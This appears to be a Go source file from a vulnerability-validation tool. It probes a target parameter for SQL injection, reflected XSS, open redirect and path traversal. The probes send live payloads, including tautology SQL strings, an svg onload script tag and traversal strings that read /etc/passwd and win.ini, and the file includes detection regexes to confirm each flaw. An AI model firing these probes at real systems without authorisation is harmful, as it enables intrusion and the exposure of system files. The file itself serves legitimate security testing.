package probe

import (
	"context"
	"regexp"
	"strings"
	"time"

	"github.com/Autumn-27/artex/cardinalize/verification"
)

// Target describes where a probe injects its payload: a URL, the parameter to inject
// into, the HTTP method, and any headers (e.g. a session cookie) needed to reach the
// vulnerable code path.
type Target struct {
	URL     string
	Param   string
	Method  string
	Headers map[string]string
}

func (t Target) method() string {
	if t.Method == "" {
		return "GET"
	}
	return t.Method
}

// base holds what every validator needs.
type base struct {
	http    *HTTPTool
	target  Target
	timeout time.Duration
}

func newBase(http *HTTPTool, t Target) base {
	if http == nil {
		http = NewHTTPTool(20 * time.Second)
	}
	return base{http: http, target: t, timeout: 25 * time.Second}
}

func (b base) ctx() (context.Context, context.CancelFunc) {
	return context.WithTimeout(context.Background(), b.timeout)
}

// send injects value into the target's parameter and sends the request.
func (b base) send(ctx context.Context, value string) Response {
	u, err := InjectQueryParam(b.target.URL, b.target.Param, value)
	if err != nil {
		return Response{URL: b.target.URL, Err: err}
	}
	return b.http.Request(ctx, b.target.method(), u, b.target.Headers, nil)
}

// ---------------------------------------------------------------------------
// SQL injection — error-based + boolean-based differential (read-only).
// ---------------------------------------------------------------------------

var sqlErrorSig = regexp.MustCompile(`(?i)(sql syntax|mysql_fetch|ORA-\d{5}|SQLITE_ERROR|sqlite3\.|PostgreSQL.*ERROR|pg_query|syntax error at or near|unterminated quoted string|unclosed quotation mark|Microsoft OLE DB|ODBC SQL Server|Warning: mysqli|Warning: pg_|you have an error in your sql)`)

// SQLiProbe proves SQL injection without modifying data: an error-based signal (a SQL
// error the payload provokes but the benign baseline does not) and a boolean-based
// signal (a TRUE condition response that materially differs from a FALSE condition).
type SQLiProbe struct{ base }

// NewSQLiProbe builds a SQLi validator for the target.
func NewSQLiProbe(http *HTTPTool, t Target) *SQLiProbe { return &SQLiProbe{newBase(http, t)} }

// RunGate runs one baseline→attack differential.
func (p *SQLiProbe) RunGate() verification.GateResult {
	ctx, cancel := p.ctx()
	defer cancel()

	baseline := p.send(ctx, "1")
	errAttack := p.send(ctx, "1'")
	truthy := p.send(ctx, "1' OR '1'='1")
	falsy := p.send(ctx, "1' AND '1'='2")

	errBased := sqlErrorSig.MatchString(errAttack.Body) && !sqlErrorSig.MatchString(baseline.Body)
	// boolean-based: TRUE differs from FALSE, and TRUE is not itself an error page.
	boolBased := truthy.Err == nil && falsy.Err == nil &&
		materiallyDifferent(truthy, falsy) && !sqlErrorSig.MatchString(truthy.Body)

	strength := 0.0
	var detail string
	switch {
	case errBased:
		strength = 0.9
		detail = "error-based: SQL error provoked by payload, absent in baseline"
	case boolBased:
		strength = 0.7
		detail = "boolean-based: TRUE/FALSE conditions yield materially different responses"
	default:
		detail = "no SQLi differential observed"
	}

	return verification.GateResult{
		Triggered: errBased || boolBased,
		Strength:  strength,
		Detail:    detail,
		Baseline:  responseDigest(baseline),
		Attack: map[string]any{
			"error_probe": responseDigest(errAttack),
			"true_probe":  responseDigest(truthy),
			"false_probe": responseDigest(falsy),
			"error_based": errBased, "boolean_based": boolBased,
		},
	}
}

// materiallyDifferent reports whether two responses differ enough to signal a
// data-driven branch (status differs, or body length differs by > ~5%).
func materiallyDifferent(a, b Response) bool {
	if a.Status != b.Status {
		return true
	}
	la, lb := len(a.Body), len(b.Body)
	if la == 0 && lb == 0 {
		return false
	}
	diff := la - lb
	if diff < 0 {
		diff = -diff
	}
	maxLen := la
	if lb > maxLen {
		maxLen = lb
	}
	return maxLen > 0 && float64(diff)/float64(maxLen) > 0.05
}

// ---------------------------------------------------------------------------
// Reflected XSS — the payload's raw HTML survives unencoded in the response.
// ---------------------------------------------------------------------------

// XSSProbe proves reflected XSS by injecting a unique marker inside HTML-breaking
// syntax and confirming the raw tags are reflected UNENCODED (not entity-escaped),
// i.e. they would execute in an HTML context.
type XSSProbe struct{ base }

// NewXSSProbe builds a reflected-XSS validator.
func NewXSSProbe(http *HTTPTool, t Target) *XSSProbe { return &XSSProbe{newBase(http, t)} }

// RunGate runs one reflection differential.
func (p *XSSProbe) RunGate() verification.GateResult {
	ctx, cancel := p.ctx()
	defer cancel()

	mk := marker("czx")
	payload := `"><svg/onload=` + mk + `>`
	baseline := p.send(ctx, mk) // benign: does the point reflect at all?
	attack := p.send(ctx, payload)

	rawReflected := strings.Contains(attack.Body, `<svg/onload=`+mk+`>`)
	encoded := strings.Contains(attack.Body, `&lt;svg/onload=`+mk) ||
		strings.Contains(attack.Body, `&lt;svg`)
	reflectsAtAll := strings.Contains(baseline.Body, mk)

	triggered := rawReflected && !encoded
	strength := 0.0
	detail := "payload not reflected unencoded"
	switch {
	case triggered:
		strength = 0.9
		detail = "reflected XSS: raw <svg/onload> payload reflected UNENCODED in an HTML context"
	case rawReflected && encoded:
		detail = "payload reflected but HTML-encoded (not exploitable)"
	case reflectsAtAll:
		detail = "parameter reflects, but the XSS payload was filtered/encoded"
	}

	return verification.GateResult{
		Triggered: triggered,
		Strength:  strength,
		Detail:    detail,
		Baseline:  responseDigest(baseline),
		Attack: map[string]any{
			"response":       responseDigest(attack),
			"marker":         mk,
			"raw_reflected":  rawReflected,
			"html_encoded":   encoded,
			"reflects_point": reflectsAtAll,
		},
	}
}

// ---------------------------------------------------------------------------
// Open redirect — the response 30x-redirects to an attacker-controlled host.
// ---------------------------------------------------------------------------

// OpenRedirectProbe proves an open redirect by injecting an external canary host and
// confirming the response redirects (Location) to it.
type OpenRedirectProbe struct {
	base
	canaryHost string
}

// NewOpenRedirectProbe builds an open-redirect validator. canaryHost is the external
// host the probe expects to be redirected to (default "cardinalize-oast.example").
func NewOpenRedirectProbe(http *HTTPTool, t Target, canaryHost string) *OpenRedirectProbe {
	if canaryHost == "" {
		canaryHost = "cardinalize-oast.example"
	}
	return &OpenRedirectProbe{newBase(http, t), canaryHost}
}

// RunGate runs one redirect differential.
func (p *OpenRedirectProbe) RunGate() verification.GateResult {
	ctx, cancel := p.ctx()
	defer cancel()

	mk := marker("czr")
	payload := "https://" + p.canaryHost + "/" + mk
	attack := p.send(ctx, payload)

	loc := attack.Headers.Get("Location")
	redirected := (attack.Status >= 300 && attack.Status < 400) &&
		(strings.Contains(loc, p.canaryHost))

	strength := 0.0
	detail := "no external redirect observed"
	if redirected {
		strength = 0.85
		detail = "open redirect: Location header points to the attacker-controlled host"
	}
	return verification.GateResult{
		Triggered: redirected,
		Strength:  strength,
		Detail:    detail,
		Baseline:  map[string]any{"payload_host": p.canaryHost},
		Attack: map[string]any{
			"response": responseDigest(attack),
			"location": loc,
			"marker":   mk,
		},
	}
}

// ---------------------------------------------------------------------------
// Path traversal — a traversal payload leaks a well-known file signature.
// ---------------------------------------------------------------------------

var passwdSig = regexp.MustCompile(`root:.*:0:0:`)
var winIniSig = regexp.MustCompile(`(?i)\[fonts\]|\[extensions\]|for 16-bit app support`)

// PathTraversalProbe proves path traversal (LFI) by reading a canonical file and
// matching its signature (read-only).
type PathTraversalProbe struct{ base }

// NewPathTraversalProbe builds a path-traversal validator.
func NewPathTraversalProbe(http *HTTPTool, t Target) *PathTraversalProbe {
	return &PathTraversalProbe{newBase(http, t)}
}

// RunGate runs one traversal differential.
func (p *PathTraversalProbe) RunGate() verification.GateResult {
	ctx, cancel := p.ctx()
	defer cancel()

	baseline := p.send(ctx, "index.html")
	payloads := []string{
		"../../../../../../etc/passwd",
		"....//....//....//....//etc/passwd",
		"%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
		"..\\..\\..\\..\\windows\\win.ini",
	}
	var hit Response
	var matched string
	for _, pl := range payloads {
		r := p.send(ctx, pl)
		if (passwdSig.MatchString(r.Body) && !passwdSig.MatchString(baseline.Body)) ||
			(winIniSig.MatchString(r.Body) && !winIniSig.MatchString(baseline.Body)) {
			hit, matched = r, pl
			break
		}
	}
	triggered := matched != ""
	strength := 0.0
	detail := "no file-leak signature observed"
	if triggered {
		strength = 0.9
		detail = "path traversal: canonical system file leaked (root:…:0:0: / win.ini)"
	}
	return verification.GateResult{
		Triggered: triggered,
		Strength:  strength,
		Detail:    detail,
		Baseline:  responseDigest(baseline),
		Attack: map[string]any{
			"response":        responseDigest(hit),
			"matched_payload": matched,
		},
	}
}
